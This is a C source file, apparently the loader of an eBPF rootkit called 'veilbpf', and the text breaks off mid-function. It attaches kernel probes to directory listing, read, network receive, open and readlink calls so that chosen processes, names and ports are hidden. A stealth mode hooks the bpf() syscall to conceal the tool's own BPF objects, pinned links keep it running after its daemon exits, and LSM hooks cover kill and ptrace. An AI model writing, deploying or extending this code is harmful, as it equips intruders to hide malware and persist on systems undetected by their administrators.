#include <stdio.h>
#include <stdlib.h>
#include <stdarg.h>
#include <string.h>
#include <strings.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/resource.h>
#include <sys/mount.h>
#include <sys/vfs.h>
#include <sys/utsname.h>
#include <linux/magic.h>
#include <linux/bpf.h>
#include <bpf/libbpf.h>
#include <bpf/bpf.h>

#include "veilbpf.h"

#ifndef BPF_FS_MAGIC
#define BPF_FS_MAGIC 0xcafe4a11
#endif

/* blobs embedded by embed.S */
extern const unsigned char veilbpf_modern_start[], veilbpf_modern_end[];
extern const unsigned char veilbpf_legacy_start[], veilbpf_legacy_end[];
extern const unsigned char veilbpf_compat_start[], veilbpf_compat_end[];
extern const unsigned char veilbpf_lsm_start[], veilbpf_lsm_end[];

/* extra kretprobe attachments that continue a truncated scan */
#define VEILBPF_GD_EXTRA_MAX 2
#define VEILBPF_RD_EXTRA_MAX 3

enum veilbpf_variant {
	HV_FULL = 0,    /* subprogram helpers, large chunks (kernel >= 5.10) */
	HV_COMPACT,     /* subprogram helpers, small chunks (5.10+ tight limit) */
	HV_COMPAT,      /* fully inlined, no bpf-to-bpf calls (4.17 .. 5.9) */
};

struct veilbpf_loader {
	struct bpf_object *obj;
	struct bpf_object *lsm_obj;
	struct bpf_program *pgd, *prd, *pnl, *pmm;
	struct bpf_program *p_gd[2], *p_rd[2], *p_rf[2], *p_rm[2];
	struct bpf_link *l_gd[2], *l_rd[2], *l_rf[2], *l_rm[2];
	struct bpf_link *l_gd_extra[VEILBPF_GD_EXTRA_MAX];
	struct bpf_link *l_rd_extra[VEILBPF_RD_EXTRA_MAX];
	int gd_extra, rd_extra;
	struct bpf_program *p_lsm[4];
	struct bpf_link *l_lsm[4];
	struct bpf_program *p_bpf[2];
	struct bpf_link *l_bpf[2];
	struct bpf_program *p_rl[4];
	struct bpf_link *l_rl[4];
	struct bpf_program *p_open[4];
	struct bpf_link *l_open[4];
	struct bpf_program *p_rx[2];
	struct bpf_link *l_rx[2];
	struct bpf_link *l_rx_extra[VEILBPF_RD_EXTRA_MAX];
	struct bpf_program *p_rm2[2];
	struct bpf_link *l_rm2[2];

	int stats_fd, lsm_stats_fd;
	int hidden_pids_fd, names_fd, ports_fd, ports_bin_fd, cfg_fd;
	int hid_ids_fd, main_pinpath_fd, ports_dec_fd;
	int lsm_hidden_pids_fd, lsm_names_fd, lsm_cfg_fd, lsm_pinpath_fd;

	int variant, hash_bytes;
	bool lsm_loaded, pin, net_attached, verbose, stealth;
	unsigned long long stealth_name_hash;
	char pin_dir[PATH_MAX];

	unsigned int pids[MAX_RESOLVED];
	int npids;
	unsigned long long name_hashes[MAX_NAMES];
	int nnames;
	unsigned int port_keys[MAX_PORTS];
	unsigned int pbin_keys[MAX_PORTS];
	unsigned int port_vals[MAX_PORTS];
	int nports;
};

static int g_verbose;

static int libbpf_log(enum libbpf_print_level lvl, const char *fmt, va_list args)
{
	if (lvl == LIBBPF_DEBUG)
		return 0;
	if (lvl == LIBBPF_INFO && !g_verbose)
		return 0;
	return vfprintf(stderr, fmt, args);
}

static const char *pin_names[] = {
	"kprobe_getdents64", "kretprobe_getdents64",
	"kretprobe_getdents64_2", "kretprobe_getdents64_3",
	"kprobe_read", "kretprobe_read",
	"kretprobe_read_2", "kretprobe_read_3", "kretprobe_read_4",
	"kprobe_recvfrom", "kretprobe_recvfrom",
	"kprobe_recvmsg", "kretprobe_recvmsg",
	"kprobe_recvmmsg", "kretprobe_recvmmsg",
	"kprobe_openat", "kretprobe_openat",
	"kprobe_open", "kretprobe_open",
	"kprobe_readextra", "kretprobe_readextra",
	"kretprobe_readextra_2", "kretprobe_readextra_3", "kretprobe_readextra_4",
	"lsm_file_open", "lsm_inode_getattr",
	"lsm_task_kill", "lsm_ptrace_access_check",
	"kprobe_bpf", "kretprobe_bpf",
	"kprobe_readlink", "kretprobe_readlink",
	"kprobe_readlinkat", "kretprobe_readlinkat",
	/* progs map keeps the tail-call loop programs (and their maps) alive
	 * after the daemon dies; without this the kernel clears a prog_array
	 * when its last user-space reference goes away */
	"progs", "stats",
	NULL,
};

static void pin_cleanup(const char *dir)
{
	char p[PATH_MAX];

	if (!dir || !*dir)
		return;
	for (int i = 0; pin_names[i]; i++) {
		snprintf(p, sizeof(p), "%s/%s", dir, pin_names[i]);
		unlink(p);
	}
	rmdir(dir);
}

void loader_cleanup_pins(const char *dir)
{
	pin_cleanup(dir);
}

static int ensure_bpffs_dir(const char *dir, bool verbose)
{
	struct statfs sf;
	char parent[PATH_MAX], *slash;
	struct stat st;

	if (statfs("/sys/fs/bpf", &sf) != 0 || sf.f_type != BPF_FS_MAGIC) {
		if (stat("/sys/fs/bpf", &st) != 0 || !S_ISDIR(st.st_mode)) {
			fprintf(stderr, "veilbpf: /sys/fs/bpf not available; pinning disabled\n");
			return -1;
		}
		if (mount("bpf", "/sys/fs/bpf", "bpf", 0, NULL) != 0 && errno != EBUSY) {
			fprintf(stderr, "veilbpf: cannot mount bpffs: %s; pinning disabled\n",
				strerror(errno));
			return -1;
		}
	}
	snprintf(parent, sizeof(parent), "%s", "/sys/fs/bpf");
	if (stat(dir, &st) == 0 && S_ISDIR(st.st_mode))
		return 0;
	/* create subdirectories under /sys/fs/bpf (usually a single level) */
	slash = strstr(dir, "/sys/fs/bpf/");
	if (slash == dir) {
		char sub[PATH_MAX], tmp[PATH_MAX], *p;

		snprintf(sub, sizeof(sub), "%s", dir + strlen("/sys/fs/bpf/"));
		snprintf(tmp, sizeof(tmp), "/sys/fs/bpf");
		for (p = strtok(sub, "/"); p; p = strtok(NULL, "/")) {
			size_t l = strlen(tmp);

			snprintf(tmp + l, sizeof(tmp) - l, "/%s", p);
			if (mkdir(tmp, 0700) != 0 && errno != EEXIST) {
				if (verbose)
					fprintf(stderr, "veilbpf: mkdir %s: %s\n", tmp,
						strerror(errno));
				return -1;
			}
		}
		return 0;
	}
	if (mkdir(dir, 0700) != 0 && errno != EEXIST)
		return -1;
	return 0;
}

static unsigned long long hash_name(const char *s, int maxbytes)
{
	unsigned long long h = 0;

	for (int i = 0; s[i] && i < maxbytes; i++)
		h = h * 131 + (unsigned char)s[i];
	return h;
}

static void port_keys(unsigned int p, unsigned int *ascii_key, unsigned int *bin_key)
{
	char hex[5];
	unsigned int a;

	snprintf(hex, sizeof(hex), "%04X", p & 0xffff);
	memcpy(&a, hex, 4);
	*ascii_key = a;
	*bin_key = (unsigned int)(unsigned short)(((p & 0xff) << 8) | ((p >> 8) & 0xff));
}

static int map_fd(struct bpf_object *obj, const char *name)
{
	struct bpf_map *m = bpf_object__find_map_by_name(obj, name);

	if (!m)
		return -1;
	return bpf_map__fd(m);
}

static bool lsm_available(void)
{
	struct utsname u;
	char buf[512];
	int fd, n;
	bool bpf = false;

	if (uname(&u) != 0)
		return false;
	if (access("/sys/kernel/btf/vmlinux", R_OK) != 0)
		return false;
	fd = open("/sys/kernel/security/lsm", O_RDONLY);
	if (fd < 0)
		return false;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return false;
	buf[n] = 0;
	for (char *p = strtok(buf, ",\n"); p; p = strtok(NULL, ",\n")) {
		if (!strcmp(p, "bpf"))
			bpf = true;
	}
	return bpf;
}

static int kernel_version(int *maj, int *min, int *pat)
{
	struct utsname u;

	if (uname(&u) != 0)
		return -1;
	*maj = *min = *pat = 0;
	if (sscanf(u.release, "%d.%d.%d", maj, min, pat) < 2)
		return -1;
	return strcmp(u.machine, "x86_64") == 0 ? 0 : -1;
}

static struct bpf_link *attach_one(struct veilbpf_loader *ld,
				   struct bpf_program *prog,
				   const char *pin_name, bool lsm)
{
	struct bpf_link *link;

	if (!prog)
		return NULL;
	link = lsm ? bpf_program__attach_lsm(prog) : bpf_program__attach(prog);
	if (!link || libbpf_get_error(link)) {
		if (g_verbose)
			fprintf(stderr, "veilbpf: attach %s failed: %s\n",
				bpf_program__name(prog), strerror(errno));
		return NULL;
	}
	if (ld->pin && pin_name) {
		char p[PATH_MAX];

		snprintf(p, sizeof(p), "%s/%s", ld->pin_dir, pin_name);
		if (bpf_link__pin(link, p) != 0 && g_verbose)
			fprintf(stderr, "veilbpf: pin %s: %s\n", p, strerror(errno));
	}
	return link;
}

/* Attach a kprobe/kretprobe program to an explicit kernel symbol. Needed
 * for programs whose SEC() name is unique (multiple BPF programs cannot
 * share one kprobe section). */
static struct bpf_link *attach_kprobe_func(struct veilbpf_loader *ld,
					   struct bpf_program *prog,
					   const char *func, bool retprobe,
					   const char *pin_name)
{
	struct bpf_link *link;

	if (!prog)
		return NULL;
	link = bpf_program__attach_kprobe(prog, retprobe, func);
	if (!link || libbpf_get_error(link)) {
		if (g_verbose)
			fprintf(stderr, "veilbpf: attach %s to %s failed: %s\n",
				bpf_program__name(prog), func, strerror(errno));
		return NULL;
	}
	if (ld->pin && pin_name) {
		char p[PATH_MAX];

		snprintf(p, sizeof(p), "%s/%s", ld->pin_dir, pin_name);
		if (bpf_link__pin(link, p) != 0 && g_verbose)
			fprintf(stderr, "veilbpf: pin %s: %s\n", p, strerror(errno));
	}
	return link;
}

static void detach_one(struct veilbpf_loader *ld, struct bpf_link **link,
		       const char *pin_name)
{
	if (!*link)
		return;
	if (ld->pin && pin_name) {
		char p[PATH_MAX];

		snprintf(p, sizeof(p), "%s/%s", ld->pin_dir, pin_name);
		unlink(p);
	}
	bpf_link__destroy(*link);
	*link = NULL;
}

static int attach_net(struct veilbpf_loader *ld)
{
	if (ld->net_attached)
		return 0;
	ld->l_rd[0] = attach_one(ld, ld->p_rd[0], "kprobe_read", false);
	ld->l_rd[1] = attach_one(ld, ld->p_rd[1], "kretprobe_read", false);
	ld->l_rf[0] = attach_one(ld, ld->p_rf[0], "kprobe_recvfrom", false);
	ld->l_rf[1] = attach_one(ld, ld->p_rf[1], "kretprobe_recvfrom", false);
	ld->l_rm[0] = attach_one(ld, ld->p_rm[0], "kprobe_recvmsg", false);
	ld->l_rm[1] = attach_one(ld, ld->p_rm[1], "kretprobe_recvmsg", false);
	if (ld->p_rm2[0])
		ld->l_rm2[0] = attach_one(ld, ld->p_rm2[0], "kprobe_recvmmsg", false);
	if (ld->p_rm2[1])
		ld->l_rm2[1] = attach_one(ld, ld->p_rm2[1], "kretprobe_recvmmsg", false);
	if (!ld->l_rd[0] || !ld->l_rd[1]) {
		fprintf(stderr, "veilbpf: failed to attach read hooks\n");
		detach_one(ld, &ld->l_rd[0], "kprobe_read");
		detach_one(ld, &ld->l_rd[1], "kretprobe_read");
		return -1;
	}
	/* extra kretprobe instances on __x64_sys_read give every scan a fresh
	 * tail-call budget; the loop state is handed over between instances */
	for (int i = 0; i < ld->rd_extra && i < VEILBPF_RD_EXTRA_MAX; i++) {
		char nm[48];
		struct bpf_link *l;

		snprintf(nm, sizeof(nm), "kretprobe_read_%d", i + 2);
		l = attach_one(ld, ld->p_rd[1], nm, false);
		if (!l) {
			if (ld->verbose)
				fprintf(stderr, "veilbpf: extra read probe %s failed\n", nm);
			break;
		}
		ld->l_rd_extra[i] = l;
	}
	ld->net_attached = true;
	return 0;
}

static void detach_net(struct veilbpf_loader *ld)
{
	if (!ld->net_attached)
		return;
	for (int i = 0; i < ld->rd_extra && i < VEILBPF_RD_EXTRA_MAX; i++) {
		char nm[48];

		snprintf(nm, sizeof(nm), "kretprobe_read_%d", i + 2);
		detach_one(ld, &ld->l_rd_extra[i], nm);
	}
	detach_one(ld, &ld->l_rd[0], "kprobe_read");
	detach_one(ld, &ld->l_rd[1], "kretprobe_read");
	detach_one(ld, &ld->l_rf[0], "kprobe_recvfrom");
	detach_one(ld, &ld->l_rf[1], "kretprobe_recvfrom");
	detach_one(ld, &ld->l_rm[0], "kprobe_recvmsg");
	detach_one(ld, &ld->l_rm[1], "kretprobe_recvmsg");
	detach_one(ld, &ld->l_rm2[0], "kprobe_recvmmsg");
	detach_one(ld, &ld->l_rm2[1], "kretprobe_recvmmsg");
	ld->net_attached = false;
}

/* fd-path tracking (open/openat) and cgroup/conntrack read filtering are
 * always active; failures are non-fatal so older kernels still get the
 * base hiding features. */
static void attach_path_hooks(struct veilbpf_loader *ld)
{
	static const char *const names[4] = {
		"kprobe_openat", "kretprobe_openat",
		"kprobe_open", "kretprobe_open",
	};

	for (int i = 0; i < 4; i++) {
		if (!ld->p_open[i])
			continue;
		ld->l_open[i] = attach_one(ld, ld->p_open[i], names[i], false);
		if (!ld->l_open[i] && ld->verbose)
			fprintf(stderr, "veilbpf: attach %s failed\n", names[i]);
	}
}

static void detach_path_hooks(struct veilbpf_loader *ld)
{
	static const char *const names[4] = {
		"kprobe_openat", "kretprobe_openat",
		"kprobe_open", "kretprobe_open",
	};

	for (int i = 0; i < 4; i++)
		detach_one(ld, &ld->l_open[i], names[i]);
}

static void attach_extra_read_hooks(struct veilbpf_loader *ld)
{
	if (ld->p_rx[0])
		ld->l_rx[0] = attach_kprobe_func(ld, ld->p_rx[0], "__x64_sys_read",
						  false, "kprobe_readextra");
	if (ld->p_rx[1])
		ld->l_rx[1] = attach_kprobe_func(ld, ld->p_rx[1], "__x64_sys_read",
						  true, "kretprobe_readextra");
	if (!ld->l_rx[0] || !ld->l_rx[1]) {
		if (ld->verbose)
			fprintf(stderr, "veilbpf: cgroup/conntrack read hooks incomplete\n");
		return;
	}
	for (int i = 0; i < ld->rd_extra && i < VEILBPF_RD_EXTRA_MAX; i++) {
		char nm[48];
		struct bpf_link *l;

		snprintf(nm, sizeof(nm), "kretprobe_readextra_%d", i + 2);
		l = attach_kprobe_func(ld, ld->p_rx[1], "__x64_sys_read",
				       true, nm);
		if (!l) {
			if (ld->verbose)
				fprintf(stderr, "veilbpf: extra readextra probe %s failed\n", nm);
			break;
		}
		ld->l_rx_extra[i] = l;
	}
}

static void detach_extra_read_hooks(struct veilbpf_loader *ld)
{
	for (int i = 0; i < ld->rd_extra && i < VEILBPF_RD_EXTRA_MAX; i++) {
		char nm[48];

		snprintf(nm, sizeof(nm), "kretprobe_readextra_%d", i + 2);
		detach_one(ld, &ld->l_rx_extra[i], nm);
	}
	detach_one(ld, &ld->l_rx[0], "kprobe_readextra");
	detach_one(ld, &ld->l_rx[1], "kretprobe_readextra");
}

/* ---- kernel-level stealth: hide our own BPF object IDs ------------------ */

#define HID_ID_PROG 1
#define HID_ID_MAP  2
#define HID_ID_LINK 3
#define HID_ID_BTF  4

struct lsm_pin_path_u {
	char s[64];
};

static void hid_add_id(struct veilbpf_loader *ld, unsigned int type,
		       unsigned int id)
{
	__u64 key;
	__u8 one = 1;

	if (ld->hid_ids_fd < 0 || !id)
		return;
	key = ((__u64)type << 32) | id;
	bpf_map_update_elem(ld->hid_ids_fd, &key, &one, BPF_ANY);
}

static void collect_obj_ids(struct veilbpf_loader *ld, struct bpf_object *obj)
{
	struct bpf_program *p;
	struct bpf_map *m;

	if (!obj || ld->hid_ids_fd < 0)
		return;
	bpf_object__for_each_program(p, obj) {
		struct bpf_prog_info info;
		__u32 len = sizeof(info);
		int fd = bpf_program__fd(p);

		if (fd < 0)
			continue;
		memset(&info, 0, sizeof(info));
		if (bpf_obj_get_info_by_fd(fd, &info, &len) == 0) {
			hid_add_id(ld, HID_ID_PROG, info.id);
			if (info.btf_id > 1)
				hid_add_id(ld, HID_ID_BTF, info.btf_id);
		}
	}
	bpf_object__for_each_map(m, obj) {
		struct bpf_map_info info;
		__u32 len = sizeof(info);
		int fd = bpf_map__fd(m);

		if (fd < 0)
			continue;
		memset(&info, 0, sizeof(info));
		if (bpf_obj_get_info_by_fd(fd, &info, &len) == 0) {
			hid_add_id(ld, HID_ID_MAP, info.id);
			if (info.btf_id > 1)
				hid_add_id(ld, HID_ID_BTF, info.btf_id);
		}
	}
}

static void collect_link_id(struct veilbpf_loader *ld, struct bpf_link *link)
{
	struct bpf_link_info info;
	__u32 len = sizeof(info);
	int fd;

	if (!link || ld->hid_ids_fd < 0)
		return;
	fd = bpf_link__fd(link);
	if (fd < 0)
		return;
	memset(&info, 0, sizeof(info));
	if (bpf_obj_get_info_by_fd(fd, &info, &len) == 0)
		hid_add_id(ld, HID_ID_LINK, info.id);
}

static void refresh_hidden_ids(struct veilbpf_loader *ld)
{
	if (!ld->stealth || ld->hid_ids_fd < 0)
		return;
	collect_obj_ids(ld, ld->obj);
	collect_obj_ids(ld, ld->lsm_obj);
	for (int i = 0; i < 2; i++) {
		collect_link_id(ld, ld->l_gd[i]);
		collect_link_id(ld, ld->l_rd[i]);
		collect_link_id(ld, ld->l_rf[i]);
		collect_link_id(ld, ld->l_rm[i]);
		collect_link_id(ld, ld->l_bpf[i]);
	}
	for (int i = 0; i < 4; i++)
		collect_link_id(ld, ld->l_lsm[i]);
	for (int i = 0; i < VEILBPF_GD_EXTRA_MAX; i++)
		collect_link_id(ld, ld->l_gd_extra[i]);
	for (int i = 0; i < VEILBPF_RD_EXTRA_MAX; i++)
		collect_link_id(ld, ld->l_rd_extra[i]);
	for (int i = 0; i < VEILBPF_RD_EXTRA_MAX; i++)
		collect_link_id(ld, ld->l_rx_extra[i]);
	for (int i = 0; i < 4; i++)
		collect_link_id(ld, ld->l_rl[i]);
	for (int i = 0; i < 4; i++)
		collect_link_id(ld, ld->l_open[i]);
	for (int i = 0; i < 2; i++) {
		collect_link_id(ld, ld->l_rx[i]);
		collect_link_id(ld, ld->l_rm2[i]);
	}
}

static void update_pinpath_map(int fd, const char *dir)
{
	struct lsm_pin_path_u pp;
	__u32 k = 0;

	if (fd < 0)
		return;
	memset(&pp, 0, sizeof(pp));
	if (dir && *dir)
		snprintf(pp.s, sizeof(pp.s), "%s", dir);
	bpf_map_update_elem(fd, &k, &pp, BPF_ANY);
}

static void update_lsm_pinpath(struct veilbpf_loader *ld, const char *dir)
{
	update_pinpath_map(ld->lsm_pinpath_fd, dir);
}

static void attach_stealth_hooks(struct veilbpf_loader *ld)
{
	if (!ld->stealth)
		return;
	if (!ld->p_bpf[0] || !ld->p_bpf[1]) {
		if (ld->verbose)
			fprintf(stderr, "veilbpf: stealth BPF programs missing; stealth disabled\n");
		ld->stealth = false;
		return;
	}
	/* record ids of already-loaded object programs/maps/btf before the
	 * bpf syscall filter becomes visible */
	collect_obj_ids(ld, ld->obj);
	collect_obj_ids(ld, ld->lsm_obj);
	update_pinpath_map(ld->main_pinpath_fd, ld->pin_dir);

	ld->l_bpf[0] = attach_one(ld, ld->p_bpf[0], "kprobe_bpf", false);
	ld->l_bpf[1] = attach_one(ld, ld->p_bpf[1], "kretprobe_bpf", false);
	if (!ld->l_bpf[0] || !ld->l_bpf[1]) {
		if (ld->verbose)
			fprintf(stderr, "veilbpf: stealth bpf() filter attach failed%s\n",
				errno == EPERM ? " (kprobes blocked?)" : "");
	}
	static const char *const rl_pins[4] = {
		"kprobe_readlink", "kretprobe_readlink",
		"kprobe_readlinkat", "kretprobe_readlinkat",
	};
	for (int i = 0; i < 4; i++) {
		if (ld->p_rl[i])
			ld->l_rl[i] = attach_one(ld, ld->p_rl[i], rl_pins[i], false);
	}
	refresh_hidden_ids(ld);
}

static void update_pid_map(int fd, unsigned int pid, bool add)
{
	__u8 one = 1;

	if (fd < 0)
		return;
	if (add)
		bpf_map_update_elem(fd, &pid, &one, BPF_ANY);
	else
		bpf_map_delete_elem(fd, &pid);
}

static void update_key_map(int fd, unsigned long long key, bool add)
{
	__u8 one = 1;

	if (fd < 0 || !key)
		return;
	if (add)
		bpf_map_update_elem(fd, &key, &one, BPF_ANY);
	else
		bpf_map_delete_elem(fd, &key);
}

static int load_main_object(struct veilbpf_loader *ld, const unsigned char *blob,
			    size_t blob_sz)
{
	struct bpf_object_open_opts opts = {
		.sz = sizeof(opts),
		.object_name = "veilbpf",
	};
	int err;

	ld->obj = bpf_object__open_mem(blob, blob_sz, &opts);
	err = libbpf_get_error(ld->obj);
	if (err) {
		ld->obj = NULL;
		return err;
	}
	err = bpf_object__load(ld->obj);
	if (err)
		goto fail;

	ld->stats_fd = map_fd(ld->obj, "stats");
	ld->hidden_pids_fd = map_fd(ld->obj, "hidden_pids");
	ld->names_fd = map_fd(ld->obj, "names");
	ld->ports_fd = map_fd(ld->obj, "ports");
	ld->ports_bin_fd = map_fd(ld->obj, "ports_bin");
	ld->ports_dec_fd = map_fd(ld->obj, "ports_dec");
	ld->cfg_fd = map_fd(ld->obj, "cfg");
	ld->hid_ids_fd = map_fd(ld->obj, "hid_ids");
	ld->main_pinpath_fd = map_fd(ld->obj, "pinpath");
	if (ld->stats_fd < 0 || ld->hidden_pids_fd < 0 || ld->names_fd < 0 ||
	    ld->ports_fd < 0 || ld->ports_bin_fd < 0 || ld->ports_dec_fd < 0 ||
	    ld->cfg_fd < 0) {
		fprintf(stderr, "veilbpf: missing maps in BPF object\n");
		err = -ENOENT;
		goto fail;
	}

	ld->pgd = bpf_object__find_program_by_name(ld->obj, "veilbpf_gd_loop");
	ld->prd = bpf_object__find_program_by_name(ld->obj, "veilbpf_rd_loop");
	ld->pnl = bpf_object__find_program_by_name(ld->obj, "veilbpf_nl_loop");
	{
		struct bpf_program *pcg = bpf_object__find_program_by_name(ld->obj, "veilbpf_cg_loop");
		struct bpf_program *pct = bpf_object__find_program_by_name(ld->obj, "veilbpf_ct_loop");

		ld->pmm = bpf_object__find_program_by_name(ld->obj, "veilbpf_mm_loop");
		if (!ld->pgd || !ld->prd || !ld->pnl || !pcg || !pct || !ld->pmm) {
			fprintf(stderr, "veilbpf: loop programs missing from BPF object\n");
			err = -ENOENT;
			goto fail;
		}
		{
			int pfd = map_fd(ld->obj, "progs");
			__u32 k = 0;
			int fd;

			if (pfd < 0) {
				fprintf(stderr, "veilbpf: progs map missing\n");
				err = -ENOENT;
				goto fail;
			}
			fd = bpf_program__fd(ld->pgd);
			err = bpf_map_update_elem(pfd, &k, &fd, BPF_ANY);
			if (!err) {
				k = 1; fd = bpf_program__fd(ld->prd);
				err = bpf_map_update_elem(pfd, &k, &fd, BPF_ANY);
			}
			if (!err) {
				k = 2; fd = bpf_program__fd(ld->pnl);
				err = bpf_map_update_elem(pfd, &k, &fd, BPF_ANY);
			}
			if (!err) {
				k = 3; fd = bpf_program__fd(pcg);
				err = bpf_map_update_elem(pfd, &k, &fd, BPF_ANY);
			}
			if (!err) {
				k = 4; fd = bpf_program__fd(pct);
				err = bpf_map_update_elem(pfd, &k, &fd, BPF_ANY);
			}
			if (!err) {
				k = 5; fd = bpf_program__fd(ld->pmm);
				err = bpf_map_update_elem(pfd, &k, &fd, BPF_ANY);
			}
			if (err) {
				err = -errno;
				fprintf(stderr, "veilbpf: prog array update failed: %s\n",
					strerror(-err));
				goto fail;
			}
		}
	}

	ld->p_gd[0] = bpf_object__find_program_by_name(ld->obj, "kp_getdents64");
	ld->p_gd[1] = bpf_object__find_program_by_name(ld->obj, "kr_getdents64");
	ld->p_rd[0] = bpf_object__find_program_by_name(ld->obj, "kp_read");
	ld->p_rd[1] = bpf_object__find_program_by_name(ld->obj, "kr_read");
	ld->p_rf[0] = bpf_object__find_program_by_name(ld->obj, "kp_recvfrom");
	ld->p_rf[1] = bpf_object__find_program_by_name(ld->obj, "kr_recvfrom");
	ld->p_rm[0] = bpf_object__find_program_by_name(ld->obj, "kp_recvmsg");
	ld->p_rm[1] = bpf_object__find_program_by_name(ld->obj, "kr_recvmsg");
	ld->p_rm2[0] = bpf_object__find_program_by_name(ld->obj, "kp_recvmmsg");
	ld->p_rm2[1] = bpf_object__find_program_by_name(ld->obj, "kr_recvmmsg");
	ld->p_bpf[0] = bpf_object__find_program_by_name(ld->obj, "kp_bpf");
	ld->p_bpf[1] = bpf_object__find_program_by_name(ld->obj, "kr_bpf");
	ld->p_rl[0] = bpf_object__find_program_by_name(ld->obj, "kp_readlink");
	ld->p_rl[1] = bpf_object__find_program_by_name(ld->obj, "kr_readlink");
	ld->p_rl[2] = bpf_object__find_program_by_name(ld->obj, "kp_readlinkat");
	ld->p_rl[3] = bpf_object__find_program_by_name(ld->obj, "kr_readlinkat");
	ld->p_open[0] = bpf_object__find_program_by_name(ld->obj, "kp_openat");
	ld->p_open[1] = bpf_object__find_program_by_name(ld->obj, "kr_openat");
	ld->p_open[2] = bpf_object__find_program_by_name(ld->obj, "kp_open");
	ld->p_open[3] = bpf_object__find_program_by_name(ld->obj, "kr_open");
	ld->p_rx[0] = bpf_object__find_program_by_name(ld->obj, "kp_read_extra");
	ld->p_rx[1] = bpf_object__find_program_by_name(ld->obj, "kr_read_extra");
	if (!ld->p_gd[0] || !ld->p_gd[1]) {
		fprintf(stderr, "veilbpf: getdents hook programs missing\n");
		err = -ENOENT;
		goto fail;
	}
	return 0;

fail:
	if (ld->obj) {
		bpf_object__close(ld->obj);
		ld->obj = NULL;
	}
	ld->stats_fd = ld->hidden_pids_fd = ld->names_fd = -1;
	ld->ports_fd = ld->ports_bin_fd = ld->ports_dec_fd = ld->cfg_fd = ld->hid_ids_fd = ld->main_pinpath_fd = -1;
	return err;
}

static int load_variant(struct veilbpf_loader *ld, int v)
{
	const unsigned char *blob;
	size_t sz;
	int err;

	switch (v) {
	case HV_FULL:
		blob = veilbpf_modern_start;
		sz = (size_t)(veilbpf_modern_end - veilbpf_modern_start);
		break;
	case HV_COMPACT:
		blob = veilbpf_legacy_start;
		sz = (size_t)(veilbpf_legacy_end - veilbpf_legacy_start);
		break;
	default:
		blob = veilbpf_compat_start;
		sz = (size_t)(veilbpf_compat_end - veilbpf_compat_start);
		v = HV_COMPAT;
		break;
	}
	err = load_main_object(ld, blob, sz);
	if (err)
		return err;
	ld->variant = v;
	/* the inlined pre-5.10 build hashes only the first 16 name bytes */
	ld->hash_bytes = (v == HV_COMPAT) ? 16 : 48;
	if (v == HV_FULL) {
		ld->gd_extra = 0;
		ld->rd_extra = 0;
	} else if (v == HV_COMPACT) {
		ld->gd_extra = 0;
		ld->rd_extra = 1;
	} else {
		ld->gd_extra = 2;
		ld->rd_extra = 3;
	}
	return 0;
}

struct veilbpf_loader *loader_create(const struct veilbpf_config *cfg,
				    bool force_legacy, bool no_lsm, bool verbose)
{
	struct veilbpf_loader *ld;
	int maj, min, pat;
	int err;

	g_verbose = verbose;
	libbpf_set_print(libbpf_log);

	ld = calloc(1, sizeof(*ld));
	if (!ld)
		return NULL;
	ld->verbose = verbose;
	ld->stats_fd = ld->lsm_stats_fd = -1;
	ld->hidden_pids_fd = ld->names_fd = ld->ports_fd = ld->ports_bin_fd = ld->ports_dec_fd = ld->cfg_fd = -1;
	ld->hid_ids_fd = -1;
	ld->main_pinpath_fd = -1;
	ld->lsm_hidden_pids_fd = ld->lsm_names_fd = ld->lsm_cfg_fd = ld->lsm_pinpath_fd = -1;
	ld->pin = cfg->pin;
	ld->stealth = cfg->stealth != 0;
	snprintf(ld->pin_dir, sizeof(ld->pin_dir), "%s", cfg->pin_dir);

	if (kernel_version(&maj, &min, &pat) != 0) {
		fprintf(stderr, "veilbpf: unsupported architecture (x86_64 only)\n");
		free(ld);
		return NULL;
	}
	if (maj < 4 || (maj == 4 && min < 17)) {
		fprintf(stderr, "veilbpf: kernel %d.%d is too old (need >= 4.17 on x86_64)\n",
			maj, min);
		free(ld);
		return NULL;
	}

	{
		struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };

		setrlimit(RLIMIT_MEMLOCK, &rl);
	}

	if (ld->pin) {
		if (ensure_bpffs_dir(ld->pin_dir, verbose) != 0) {
			ld->pin = false;
		} else {
			pin_cleanup(ld->pin_dir);
			ensure_bpffs_dir(ld->pin_dir, verbose);
		}
	}

	/* Variant selection:
	 *   kernel >= 5.10: full, then compact fallback (both use bpf-to-bpf
	 *                   helper calls; mixing calls with tail calls requires
	 *                   5.10+)
	 *   kernel <  5.10: compat (all helpers inlined, no bpf-to-bpf calls) */
	{
		bool old_kernel = maj < 5 || (maj == 5 && min < 10);

		if (force_legacy || old_kernel) {
			err = load_variant(ld, HV_COMPAT);
			if (err) {
				fprintf(stderr, "veilbpf: BPF load failed: %s (try --verbose)\n",
					strerror(-err));
				goto fail;
			}
		} else {
			err = load_variant(ld, HV_FULL);
			if (err) {
				if (verbose)
					fprintf(stderr, "veilbpf: full BPF object rejected (%s), retrying compact\n",
						strerror(-err));
				err = load_variant(ld, HV_COMPACT);
				if (err) {
					if (verbose)
						fprintf(stderr, "veilbpf: compact BPF object rejected (%s), retrying compat\n",
							strerror(-err));
					err = load_variant(ld, HV_COMPAT);
				}
				if (err) {
					fprintf(stderr, "veilbpf: BPF load failed: %s (try --verbose)\n",
						strerror(-err));
					goto fail;
				}
			}
		}
		if (verbose) {
			static const char *const names[] = { "full", "compact", "compat" };
			size_t sz = ld->variant == HV_FULL ?
				(size_t)(veilbpf_modern_end - veilbpf_modern_start) :
				ld->variant == HV_COMPACT ?
				(size_t)(veilbpf_legacy_end - veilbpf_legacy_start) :
				(size_t)(veilbpf_compat_end - veilbpf_compat_start);

			fprintf(stderr, "veilbpf: kernel %d.%d.%d, using %s BPF object (%zu bytes)\n",
				maj, min, pat, names[ld->variant], sz);
		}
	}

	/* cfg[2] = daemon tgid for bypass */
	{
		__u32 k = 2;
		__u64 v = (__u64)getpid();

		if (bpf_map_update_elem(ld->cfg_fd, &k, &v, BPF_ANY) != 0) {
			fprintf(stderr, "veilbpf: cfg update failed: %s\n", strerror(errno));
			goto fail;
		}
	}

	ld->l_gd[0] = attach_one(ld, ld->p_gd[0], "kprobe_getdents64", false);
	ld->l_gd[1] = attach_one(ld, ld->p_gd[1], "kretprobe_getdents64", false);
	if (!ld->l_gd[0] || !ld->l_gd[1]) {
		fprintf(stderr, "veilbpf: failed to attach getdents64 hooks%s\n",
